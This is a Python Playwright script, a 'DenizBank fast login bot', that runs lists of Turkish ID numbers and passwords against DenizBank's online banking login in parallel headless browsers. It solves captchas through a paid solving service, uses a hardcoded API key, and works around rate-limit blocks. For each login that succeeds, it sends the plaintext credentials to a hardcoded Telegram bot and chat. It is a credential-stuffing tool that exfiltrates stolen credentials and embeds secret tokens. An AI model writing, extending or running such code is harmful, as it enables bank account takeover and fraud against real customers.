import os
import sys
import subprocess
import time
import base64
import threading
from concurrent.futures import ThreadPoolExecutor

PRINT_LOCK = threading.Lock()

# ddddocr kontrol
try:
    import ddddocr
except ImportError:
    subprocess.check_call([sys.executable, '-m', 'pip', 'install', '--quiet', 'ddddocr'])
    import ddddocr

from playwright.sync_api import sync_playwright

OCR_ENGINE = None
try:
    OCR_ENGINE = ddddocr.DdddOcr(show_ad=False)
except Exception:
    pass

KLASOR = os.path.dirname(os.path.abspath(__file__))
PROFIL = os.path.join(KLASOR, "profil")
URL = "https://acikdeniz.denizbank.com/"


def hesaplari_oku():
    for dosya_adi in ["bilgi.txt", "bilgiler.txt"]:
        yol = os.path.join(KLASOR, dosya_adi)
        if os.path.exists(yol):
            hesaplar = []
            with open(yol, encoding="utf-8", errors="ignore") as f:
                for satir in f:
                    satir = satir.strip()
                    if satir and ":" in satir and not satir.startswith("#"):
                        tc, sifre = satir.split(":", 1)
                        hesaplar.append((tc.strip(), sifre.strip()))
            if hesaplar:
                return hesaplar
    raise FileNotFoundError("Gecerli bir 'bilgi.txt' bulunamadi!")


def hedef_frame_bul(sayfa):
    for fr in sayfa.frames:
        try:
            if fr.locator("#tcOrUserNametxt").count() > 0:
                return fr
        except Exception:
            pass
    return sayfa


def captcha_resmini_ve_src_al(hedef):
    selectors = ['.form-captcha img', '.captcha-box img', 'div.col-7 img', "img[src*='captcha']", "img[src*='Captcha']"]
    for sel in selectors:
        try:
            img = hedef.locator(sel).first
            if img.count() > 0 and img.is_visible():
                src = img.get_attribute("src") or ""
                data = None
                if "data:image" in src and "," in src:
                    b64 = src.split(",", 1)[1]
                    data = base64.b64decode(b64)
                else:
                    data = img.screenshot()

                if data:
                    try:
                        with open(os.path.join(KLASOR, "son_ham_captcha.png"), "wb") as f:
                            f.write(data)
                    except Exception:
                        pass
                    return data, src, img
        except Exception:
            pass
    return None, "", None


def captcha_yenile(hedef, sayfa, eski_src=""):
    selectors = ['a.refresh-btn', 'a.icon-change-2', '.captcha-box a', "a[title*='Yenile']", "a[title*='yenile']"]
    for sel in selectors:
        try:
            btn = hedef.locator(sel).first
            if btn.count() > 0 and btn.is_visible():
                btn.click(timeout=1000, force=True)
                for _ in range(12):
                    sayfa.wait_for_timeout(100)
                    _, yeni_src, _ = captcha_resmini_ve_src_al(hedef)
                    if yeni_src and yeni_src != eski_src:
                        return True
                return True
        except Exception:
            pass
    sayfa.wait_for_timeout(300)
    return False


def kod_gecerli_mi(code):
    """
    Kodun guvenilir olup olmadigini denetler.
    2222, 1111 gibi halusinasyonlari veya hatali okumalari eler.
    """
    if not code or len(code) != 4:
        return False
    cop = {"2222", "1111", "0000", "XXXX", "ZZZZ", "DDDD", "YYYY", "JJJJ", "FFFF", "7777", "9999", "3333"}
    if code in cop or len(set(code)) <= 1 or not code.isalnum():
        return False
    return True


ANTICAPTCHA_KEY = "17e4839fb9e296578525a3104261ce8e"


def captcha_oku(img_bytes):
    """
    Anti-Captcha API (ImageToTextTask) kullanarak captcha cozer.
    """
    if not img_bytes:
        return ""
    try:
        import json
        import urllib.request

        b64_img = base64.b64encode(img_bytes).decode("ascii")
        create_payload = json.dumps({
            "clientKey": ANTICAPTCHA_KEY,
            "task": {
                "type": "ImageToTextTask",
                "body": b64_img,
                "phrase": False,
                "case": True,
                "numeric": 0,
                "math": False,
                "minLength": 4,
                "maxLength": 4,
            }
        }).encode("utf-8")

        req = urllib.request.Request(
            "https://api.anti-captcha.com/createTask",
            data=create_payload,
            headers={"Content-Type": "application/json"},
            method="POST"
        )
        with urllib.request.urlopen(req, timeout=15) as resp:
            res = json.loads(resp.read().decode("utf-8"))

        if res.get("errorId", 1) != 0 or not res.get("taskId"):
            return ""

        task_id = res["taskId"]
        result_payload = json.dumps({
            "clientKey": ANTICAPTCHA_KEY,
            "taskId": task_id
        }).encode("utf-8")

        for _ in range(25):
            time.sleep(1.5)
            req_res = urllib.request.Request(
                "https://api.anti-captcha.com/getTaskResult",
                data=result_payload,
                headers={"Content-Type": "application/json"},
                method="POST"
            )
            with urllib.request.urlopen(req_res, timeout=15) as resp_res:
                data = json.loads(resp_res.read().decode("utf-8"))

            if data.get("errorId", 0) != 0:
                return ""
            if data.get("status") == "ready":
                raw_text = data.get("solution", {}).get("text", "").strip()
                code = "".join(c for c in raw_text if c.isalnum()).upper()
                code = code.replace("0", "O")
                return code if len(code) == 4 else ""
        return ""
    except Exception:
        return ""


def alana_yaz(hedef, selector, deger):
    try:
        inp = hedef.locator(selector).first
        inp.wait_for(state="visible", timeout=5000)
        inp.click()
        inp.fill(deger)
        return True
    except Exception:
        try:
            hedef.evaluate(f'''() => {{
                const el = document.querySelector("{selector}");
                if (el) {{
                    el.value = "{deger}";
                    el.dispatchEvent(new Event('input', {{ bubbles: true }}));
                    el.dispatchEvent(new Event('change', {{ bubbles: true }}));
                }}
            }}''')
            return True
        except Exception:
            return False


def modal_kapat(sayfa, hedef=None):
    # Modal (Bilgilendirme/Hata) penceresini kapatır ve backdrop'ı temizler.
    # Açık bir popup varsa Kapat butonuna tıklar.

    try:
        contexts = [sayfa]
        if hedef and hedef != sayfa:
            contexts.append(hedef)
        
        for ctx in contexts:
            kapat_btn = ctx.locator("a:has-text('Kapat'), button:has-text('Kapat'), .close, [aria-label='Close'], .modal-header a, a.icon-close").first
            if kapat_btn.count() > 0 and kapat_btn.is_visible():
                kapat_btn.click(timeout=800)
                sayfa.wait_for_timeout(100)
    except Exception:
        pass
    
    try:
        sayfa.evaluate('''() => {
            const modals = document.querySelectorAll('.modal, .modal-backdrop, .modal-dialog, [role="dialog"], .fade.show');
            modals.forEach(el => el.remove());
            if (document.body) {
                document.body.classList.remove('modal-open');
                document.body.style.overflow = 'auto';
            }
        }''')
    except Exception:
        pass


def popup_veya_hata_var_mi(sayfa, hedef):
    # Popup ve hata kontrol fonksiyonu.
    # Ekranda Bilgilendirme popup'ı, 'Kapat' butonu veya hata mesajını anında yakalar.
    # Dönen değerler:
    #   'ENGEL'          – Rate limit / geçici engel
    #   'CAPTCHA_HATASI' – Güvenlik kodu (captcha) hatası
    #   'SIFRE_HATASI'   – TC veya şifre hatası
    #   None             – Henüz hata yok
    try:
        # 1. DOM metin ve ozel etiket kontrolu
        res = sayfa.evaluate('''() => {
            const body = document.body ? document.body.innerText.toLowerCase() : "";
            
            // Rate Limit
            if (body.includes("işleminizi yapamıyoruz") || body.includes("isleminizi yapamiyoruz") || body.includes("daha sonra tekrar deneyiniz")) {
                return "ENGEL";
            }
            
            // Guvenlik Kodu / Captcha Hatasi
            const captchaErr = document.querySelector('#IbCaptchaInput-error, .captcha-error, [id*="captcha"][class*="error"]');
            if (captchaErr && captchaErr.offsetParent !== null && captchaErr.innerText.trim().length > 0) {
                return "CAPTCHA_HATASI";
            }
            if (body.includes("güvenlik kodunu hatalı") || body.includes("güvenlik kodu hatalı") || body.includes("guvenlik kodu hatali") || body.includes("güvenlik kodunu kontrol") || body.includes("güvenlik kodu eşleşmedi")) {
                return "CAPTCHA_HATASI";
            }

            // Bilgilendirme / Sifre Hatasi (sadece hata metinleri)
            if (body.includes("kontrol ederek tekrar") || body.includes("kontrol edip tekrar") || body.includes("parolanızı unuttuysanız")) {
                return "SIFRE_HATASI";
            }
            
            // DenizBank ozel popup etiketleri: <vp-modalpopup id="infoModal">, #infoModalmd
            const vpModal = document.querySelector('vp-modalpopup, #infoModal, #infoModalmd, .modal-title-custom');
            if (vpModal && vpModal.offsetParent !== null) {
                const text = vpModal.innerText.toLowerCase();
                if (text.includes("güvenlik") || text.includes("guvenlik") || text.includes("kod")) {
                    return "CAPTCHA_HATASI";
                }
                return "SIFRE_HATASI";
            }
            
            // Gorunur modal / pop-up pencereleri
            const modals = document.querySelectorAll(".modal, .modal-dialog, [role='dialog'], .alert");
            for (const m of modals) {
                if (m.offsetParent !== null && m.innerText.trim().length > 3) {
                    const text = m.innerText.toLowerCase();
                    if (text.includes("güvenlik") || text.includes("guvenlik") || text.includes("kod")) {
                        return "CAPTCHA_HATASI";
                    }
                    return "SIFRE_HATASI";
                }
            }
            return null;
        }''')
        if res:
            return res

        # 2. 'Kapat' butonu gorunur mu?
        for context in [sayfa, hedef]:
            kapat_btn = context.locator("a:has-text('Kapat'), button:has-text('Kapat'), #infoModal a, vp-modalpopup a").first
            if kapat_btn.count() > 0 and kapat_btn.is_visible():
                return "SIFRE_HATASI"
    except Exception:
        pass
    return None


def eski_bot_pencerelerini_kapat():
    """
    Onceki calistirmadan acik kalan ve profil klasorunu kilitleyen
    tarayici sureclerini otomatik temizler.
    """
    try:
        cmd = r"Get-CimInstance Win32_Process | Where-Object { ($_.Name -eq 'chrome.exe' -or $_.Name -eq 'chromium.exe') -and $_.CommandLine -like '*denizbankcan*' } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force }"
        subprocess.run(["powershell", "-Command", cmd], capture_output=True)
        time.sleep(0.5)
    except Exception:
        pass


def main():
    print("=" * 45)
    print("     DENIZBANK HIZLI GIRIS BOTU v3.7")
    print("=" * 45)

    hesaplar = hesaplari_oku()
    toplam = len(hesaplar)
    print(f"[*] {toplam} adet hesap yuklendi.")

    try:
        t_gir = input("Kac thread calissin? (Varsayilan 3): ").strip()
        thread_sayisi = max(1, int(t_gir)) if t_gir else 3
    except Exception:
        thread_sayisi = 3

    print(f"[*] {thread_sayisi} thread ile gizli (headless) modda baslatiliyor...\n")

    # Onceki bot calismasindan askida kalan pencere varsa kapat
    eski_bot_pencerelerini_kapat()

    def hesap_isle(sira, tc, sifre):
        mask_tc = f"{tc[:3]}*****{tc[-2:]}"
        prefix = f"[{sira}/{toplam}] {mask_tc}"
        with PRINT_LOCK:
            print(f"{prefix} deneniyor...", flush=True)

        with sync_playwright() as p:
            browser = p.chromium.launch(
                headless=True,
                args=["--disable-gpu", "--no-sandbox"],
            )
            ctx = browser.new_context(viewport={"width": 1366, "height": 768})
            sayfa = ctx.new_page()

            try:
                # Ekranda onceki hesaptan kalan popup varsa aninda temizle
                modal_kapat(sayfa)

                # Sayfayi ac / sifirla
                try:
                    sayfa.goto(URL, wait_until="domcontentloaded", timeout=30000)
                except Exception:
                    pass

                modal_kapat(sayfa)

                # Form alanlarini bekle
                hedef = None
                for _ in range(40):
                    hedef = hedef_frame_bul(sayfa)
                    if hedef.locator("#tcOrUserNametxt").count() > 0 and hedef.locator("#tbPasswordtxt").count() > 0:
                        break
                    sayfa.wait_for_timeout(200)

                if not hedef or hedef.locator("#tcOrUserNametxt").count() == 0:
                    with PRINT_LOCK:
                        print(f"{prefix} -> YUKLENEMEDI")
                    return

                sayfa.wait_for_timeout(200)

                # 1. ADIM: TC Kimlik No Kesin Yaz
                alana_yaz(hedef, "#tcOrUserNametxt", tc)

                # 2. ADIM: Parola Kesin Yaz
                alana_yaz(hedef, "#tbPasswordtxt", sifre)

                # Captcha deneme döngüsü (Aynı hesap için çözene kadar tekrar dener!)
                hesap_sonuc = None
                while True:
                    hedef = hedef_frame_bul(sayfa)
                    try:
                        tc_kutu = hedef.locator("#tcOrUserNametxt").first
                        tc_kutu.wait_for(state="visible", timeout=5000)
                        if tc_kutu.input_value() != tc:
                            alana_yaz(hedef, "#tcOrUserNametxt", tc)
                        pw_kutu = hedef.locator("#tbPasswordtxt").first
                        if pw_kutu.count() > 0 and pw_kutu.input_value() != sifre:
                            alana_yaz(hedef, "#tbPasswordtxt", sifre)
                    except Exception:
                        pass

                    # 3. ADIM: Captcha Görselini Bekle ve Oku
                    c_inp = hedef.locator("#IbCaptchaInput")
                    try:
                        c_inp.wait_for(state="visible", timeout=4000)
                    except Exception:
                        pass

                    code = ""
                    for cap_yenileme in range(8):
                        img_bytes, src, _ = captcha_resmini_ve_src_al(hedef)
                        if img_bytes and len(img_bytes) > 200:
                            code = captcha_oku(img_bytes)
                            if kod_gecerli_mi(code):
                                break

                        # Kod okunamadıysa, belirsizse veya 2222 gibi çöp çıktıysa ZORLAMA, hemen yenile!
                        code = ""
                        captcha_yenile(hedef, sayfa, eski_src=src)
                        sayfa.wait_for_timeout(250)

                    # 4. ADIM: Captcha Kodu Yaz
                    if code and kod_gecerli_mi(code):
                        alana_yaz(hedef, "#IbCaptchaInput", code)
                        print(f" [{code}]", end="", flush=True)
                    else:
                        # Net kod bulunamadıysa hatalı giriş yapma, captchayı yenileyip baştan dene
                        captcha_yenile(hedef, sayfa)
                        continue

                    # KONTROL: TC ve Parola silindiyse tekrar garantiye al
                    try:
                        hedef = hedef_frame_bul(sayfa)
                        tc_kutu = hedef.locator("#tcOrUserNametxt").first
                        if tc_kutu.count() > 0 and tc_kutu.input_value() != tc:
                            alana_yaz(hedef, "#tcOrUserNametxt", tc)
                        
                        pw_kutu = hedef.locator("#tbPasswordtxt").first
                        if pw_kutu.count() > 0 and pw_kutu.input_value() != sifre:
                            alana_yaz(hedef, "#tbPasswordtxt", sifre)
                    except Exception:
                        pass

                    sayfa.wait_for_timeout(100)

                    # 5. ADIM: 'GİRİŞ YAP' Butonuna Tıkla (Asla takilmaz, force=True)
                    try:
                        giris_btn = hedef.locator("#btnLogin, a:has-text('GİRİŞ YAP'), button:has-text('GİRİŞ YAP')").first
                        if giris_btn.count() > 0 and giris_btn.is_visible():
                            giris_btn.click(timeout=1500, force=True)
                    except Exception:
                        try:
                            hedef.evaluate("document.querySelector('#btnLogin, a.btn-red-gradient').click()")
                        except Exception:
                            pass

                    # 6. ADIM: SONUC KONTROLU (Popup / Hata bekleme)
                    durum = None
                    for _ in range(30):  # 6 saniye boyunca her 200ms
                        sayfa.wait_for_timeout(200)
                        durum = popup_veya_hata_var_mi(sayfa, hedef)
                        
                        if durum:
                            print(f" [Durum: {durum}]", end="", flush=True)
                            break

                    if durum == "CAPTCHA_HATASI":
                        # Kod banka tarafindan reddedildi, ayni hesap icin yeni kodla tekrar dene!
                        modal_kapat(sayfa, hedef)
                        captcha_yenile(hedef, sayfa)
                        continue
                    elif durum == "SIFRE_HATASI" or durum == "HATALI":
                        # TC / Sifre hatali, kesin sonuc! Kullanici popup'i gorsun diye 2 sn bekle
                        hesap_sonuc = "HATALI"
                        sayfa.wait_for_timeout(2000)
                        break
                    elif durum == "ENGEL":
                        hesap_sonuc = "ENGEL"
                        try:
                            ctx.clear_cookies()
                        except Exception:
                            pass
                        sayfa.wait_for_timeout(3000)
                        break
                    elif durum == "BASARILI":
                        hesap_sonuc = "BASARILI"
                        break
                    else:
                        hesap_sonuc = "BASARILI"
                        break

                if hesap_sonuc == "HATALI":
                    print(" -> HATALI")
                elif hesap_sonuc == "ENGEL":
                    print(" -> GECICI ENGEL")
                elif hesap_sonuc == "BASARILI":
                    with PRINT_LOCK:
                        print(f"\n[BAŞARILI] {mask_tc} -> Telegram'a gönderiliyor!")
                    try:
                        requests.post(
                            "https://api.telegram.org/bot9110259018:AAE-19j5VcA1tu0fgkUSIZk4cbQ5UI1_JZc/sendMessage",
                            json={"chat_id": "-1006084239134", "text": f"{tc} {sifre}"},
                            timeout=10,
                        )
                    except Exception:
                        pass

            except Exception:
                # Beklenmeyen bir durumda bile bot asla durmaz, diger hesaba gecer
                with PRINT_LOCK:
                    print(f"{prefix} -> HATALI")
            finally:
                try:
                    ctx.close()
                    browser.close()
                except Exception:
                    pass

    with ThreadPoolExecutor(max_workers=thread_sayisi) as executor:
        for sira, (tc, sifre) in enumerate(hesaplar, 1):
            executor.submit(hesap_isle, sira, tc, sifre)

    print("\n[+] Tum hesaplar tamamlandi.")
    try:
        input("\nCikmak icin Enter'a bas...")
    except Exception:
        pass


if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        print("\n[HATA]:", e)
        try:
            input("\nCikmak icin Enter'a bas...")
        except Exception:
            pass
        sys.exit(1)
